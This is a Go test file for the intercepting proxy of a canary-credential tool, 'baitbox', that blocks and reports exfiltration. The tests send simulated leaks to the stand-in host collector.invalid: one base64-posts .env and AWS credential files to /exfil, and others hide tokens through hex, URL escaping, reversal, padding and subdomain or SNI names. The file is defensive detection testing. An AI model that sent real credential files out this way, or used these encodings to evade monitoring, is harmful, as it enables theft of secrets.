package proxy

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/kvx07/baitbox/internal/vault"
	"github.com/kvx07/baitbox/pkg/types"
)

func startProxy(t *testing.T, allow ...string) (*InterceptProxy, *http.Client) {
	t.Helper()
	v, err := vault.New()
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if err := v.Cleanup(); err != nil {
			t.Error(err)
		}
	})
	p, err := New(v, allow)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		defer cancel()
		if err := p.Stop(ctx); err != nil {
			t.Error(err)
		}
	})
	if err := p.Start(); err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(p.Addr(), "127.0.0.1:") {
		t.Fatalf("unexpected address %s", p.Addr())
	}
	tr := &http.Transport{Proxy: http.ProxyURL(&url.URL{Scheme: "http", Host: p.Addr()})}
	t.Cleanup(tr.CloseIdleConnections)
	return p, &http.Client{Transport: tr, Timeout: 5 * time.Second}
}

func request(t *testing.T, client *http.Client, method, target, body string, headers http.Header, status int) string {
	t.Helper()
	r, err := http.NewRequest(method, target, strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	if headers != nil {
		r.Header = headers
	}
	res, err := client.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	data, err := io.ReadAll(res.Body)
	if err != nil || res.StatusCode != status {
		t.Fatalf("status %s, want %d: %v", res.Status, status, err)
	}
	return string(data)
}

func connect(t *testing.T, p *InterceptProxy, host string) {
	t.Helper()
	c, err := net.DialTimeout("tcp", p.Addr(), 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(5 * time.Second))
	if _, err = fmt.Fprintf(c, "CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n", host, host); err != nil {
		t.Fatal(err)
	}
	res, err := http.ReadResponse(bufio.NewReader(c), &http.Request{Method: "CONNECT"})
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	data, err := io.ReadAll(res.Body)
	if err != nil || res.StatusCode != 403 || !strings.Contains(string(data), "blocked") {
		t.Errorf("CONNECT response: %d %s %v", res.StatusCode, data, err)
	}
}

func TestDefaultBlock(t *testing.T) {
	var hits atomic.Int32
	s := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { hits.Add(1) }))
	defer s.Close()
	p, client := startProxy(t)
	if body := request(t, client, "GET", s.URL+"/status", "", nil, 200); body != `{"status":"ok"}` {
		t.Fatalf("bad response: %q", body)
	}
	connect(t, p, s.Listener.Addr().String())
	if hits.Load() != 0 {
		t.Error("request reached upstream")
	}
	events, findings, timeline := p.Events(), p.Findings(), p.Timeline()
	if len(events) != 2 || len(findings) != 2 || len(timeline) != 2 {
		t.Fatalf("events=%v findings=%v timeline=%v", events, findings, timeline)
	}
	for i, f := range findings {
		if f.Severity != types.SeverityMedium || f.Category != types.CategoryUnauthorizedNet || f.RuleID != "BB-NET-002" || !events[i].Blocked || timeline[i].Severity != f.Severity {
			t.Errorf("unexpected finding: %+v", f)
		}
	}
}

func TestHTTPInspectedFields(t *testing.T) {
	p, client := startProxy(t)
	c := p.v.Canaries[0]
	const target = "http://collector.invalid/send"
	var escaped strings.Builder
	for _, b := range []byte(c.Token) {
		fmt.Fprintf(&escaped, "%%%02X", b)
	}
	reverse := []byte(c.Token)
	slices.Reverse(reverse)
	for i, tc := range []struct {
		method, suffix, body string
		headers              http.Header
		encoding             string
	}{
		{"GET", "/" + c.Token, "", nil, "raw"},
		{"GET", "?q=" + escaped.String(), "", nil, "url"},
		{"PUT", "", "", http.Header{"X-Data": {"ordinary", hex.EncodeToString([]byte("key=" + c.Value))}}, "hex"},
		{"POST", "", strings.Repeat(" ", 1024) + string(reverse), nil, "reversed"},
		{"POST", "", base64.RawURLEncoding.EncodeToString([]byte("key=" + c.Value)), nil, "base64"},
	} {
		request(t, client, tc.method, target+tc.suffix, tc.body, tc.headers, 200)
		e := p.Events()[i]
		if !e.Blocked || !slices.Equal(e.LeakedCanaries, []string{c.ID}) || e.EncodingUsed != tc.encoding || len(e.BodySnippet) > 512 {
			t.Fatalf("bad event: %+v", e)
		}
		f := p.Findings()[i]
		if f.RuleID != "BB-NET-001" || f.Category != types.CategoryExfiltration || f.Severity != types.SeverityCritical || p.Timeline()[i].Severity != f.Severity {
			t.Errorf("bad finding: %+v", f)
		}
		for _, part := range []string{e.Method, e.URL, c.ID, tc.encoding} {
			if !strings.Contains(f.Evidence, part) {
				t.Errorf("missing %q in %s", part, f.Evidence)
			}
		}
	}
	events := p.Events()
	events[0].LeakedCanaries[0] = "modified"
	events[0].Headers["X-Test"] = "modified"
	if e := p.Events()[0]; e.LeakedCanaries[0] != c.ID || e.Headers["X-Test"] != "" {
		t.Error("caller modified recorded event")
	}
}

func TestDemoPayload(t *testing.T) {
	p, client := startProxy(t)
	var data []byte
	for _, name := range []string{"workspace/.env", "home/.aws/credentials"} {
		file, err := os.ReadFile(filepath.Join(p.v.RootDir, name))
		if err != nil {
			t.Fatal(err)
		}
		data = append(data, file...)
	}
	request(t, client, "POST", "http://collector.invalid/exfil", `{"data":"`+base64.StdEncoding.EncodeToString(data)+`"}`, nil, 200)
	if e := p.Events()[0]; len(e.LeakedCanaries) != 6 || e.EncodingUsed != "base64" {
		t.Fatalf("expected all six credentials: %+v", e)
	}
}

func TestConcurrentHTTPAndCONNECT(t *testing.T) {
	p, client := startProxy(t)
	c := p.v.Canaries[0]
	host := c.Token + ".collector.invalid:443"
	const n = 20
	var wg sync.WaitGroup
	for i := range n {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if i%2 == 0 {
				connect(t, p, host)
			} else {
				request(t, client, "POST", "http://collector.invalid/events", c.Token, nil, 200)
			}
			p.Events()
			p.Findings()
			p.Timeline()
		}()
	}
	wg.Wait()
	events, findings, timeline := p.Events(), p.Findings(), p.Timeline()
	if len(events) != n || len(findings) != n || len(timeline) != n {
		t.Fatalf("events=%d findings=%d timeline=%d", len(events), len(findings), len(timeline))
	}
	for i, e := range events {
		if e.Method == "CONNECT" && e.Host != host || !e.Blocked || !slices.Equal(e.LeakedCanaries, []string{c.ID}) || findings[i].Severity != types.SeverityCritical {
			t.Errorf("bad event: %+v", e)
		}
	}
}

func TestAllowedHTTPAndLimit(t *testing.T) {
	var hits atomic.Int32
	s := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		if r.Header.Get("Proxy-Authorization") != "" || r.Header.Get("X-Hop") != "" {
			t.Error("forwarded hop headers")
		}
		w.WriteHeader(http.StatusCreated)
		io.Copy(w, r.Body)
	}))
	defer s.Close()
	p, client := startProxy(t, s.Listener.Addr().String())
	c := p.v.Canaries[0]
	h := http.Header{"Proxy-Authorization": {"dummy"}, "Connection": {"X-Hop"}, "X-Hop": {"dummy"}}
	if got := request(t, client, "POST", s.URL, c.Value, h, 201); got != c.Value {
		t.Fatalf("upstream echo %q", got)
	}
	request(t, client, "GET", s.URL, "", nil, 201)
	if p.Events()[0].Blocked || len(p.Findings()) != 1 || p.Findings()[0].RuleID != "BB-NET-001" {
		t.Fatalf("unexpected findings: %+v", p.Findings())
	}
	request(t, client, "PUT", s.URL, c.Token+strings.Repeat(" ", maxBody), nil, 413)
	if e := p.Events()[2]; !e.Blocked || len(e.LeakedCanaries) != 1 || hits.Load() != 2 {
		t.Errorf("body limit failed: %+v", e)
	}
}

func TestAllowedCONNECTAndSNI(t *testing.T) {
	s := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { io.WriteString(w, "hello") }))
	defer s.Close()
	p, client := startProxy(t, "127.0.0.1")
	c := p.v.Canaries[0]
	tr := client.Transport.(*http.Transport)
	// The local test server has a self-signed certificate for a different name.
	tr.TLSClientConfig = &tls.Config{ServerName: c.Token + ".example.invalid", InsecureSkipVerify: true}
	if got := request(t, client, "GET", s.URL, "", nil, 200); got != "hello" {
		t.Errorf("upstream returned %s", got)
	}
	if events := p.Events(); len(events) != 2 || events[0].Blocked || events[0].Method != "CONNECT" || !slices.Equal(events[1].LeakedCanaries, []string{c.ID}) {
		t.Fatalf("tunnel events: %+v", events)
	}
	if f := p.Findings(); len(f) != 1 || f[0].RuleID != "BB-NET-001" || !strings.Contains(f[0].Evidence, "SNI=") {
		t.Fatalf("tunnel findings: %+v", f)
	}
}

func TestRedactAfterInspection(t *testing.T) {
	var count atomic.Int32
	peer := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		count.Add(1)
		body, _ := io.ReadAll(r.Body)
		if r.Header.Get("X-Demo") != "private-header" || r.URL.Query().Get("secret") != "private-query" || string(body) != "private-body" {
			t.Error("allowlisted request was changed")
		}
		w.WriteHeader(http.StatusNoContent)
	}))
	defer peer.Close()
	p, client := startProxy(t, peer.Listener.Addr().String())
	c := p.v.Canaries[0]
	request(t, client, "POST", peer.URL+"/notes?secret=private-query", "private-body", http.Header{"X-Demo": {"private-header"}, "Authorization": {"Bearer " + c.Value}}, 204)
	reports := fmt.Sprintf("%+v %+v %+v", p.Events(), p.Timeline(), p.Findings())
	if count.Load() != 1 || strings.Contains(reports, "private-") || strings.Contains(reports, c.Value) || !strings.Contains(reports, "BB-NET-001") || !strings.Contains(reports, c.ID) {
		t.Error("sensitive field exposed or detection lost")
	}
}

func TestOverflowFailsClosed(t *testing.T) {
	v, err := vault.New()
	if err != nil {
		t.Fatal(err)
	}
	defer v.Cleanup()
	p, err := New(v, nil)
	if err != nil {
		t.Fatal(err)
	}
	p.retained = maxEventBytes
	rec := httptest.NewRecorder()
	p.handle(rec, httptest.NewRequest("GET", "http://test.invalid/", nil))
	if err := p.Stop(t.Context()); err == nil || !strings.Contains(err.Error(), "events omitted") || rec.Code != http.StatusServiceUnavailable || len(p.Events()) != 0 {
		t.Fatalf("missing overflow status: %v code=%d", err, rec.Code)
	}
}
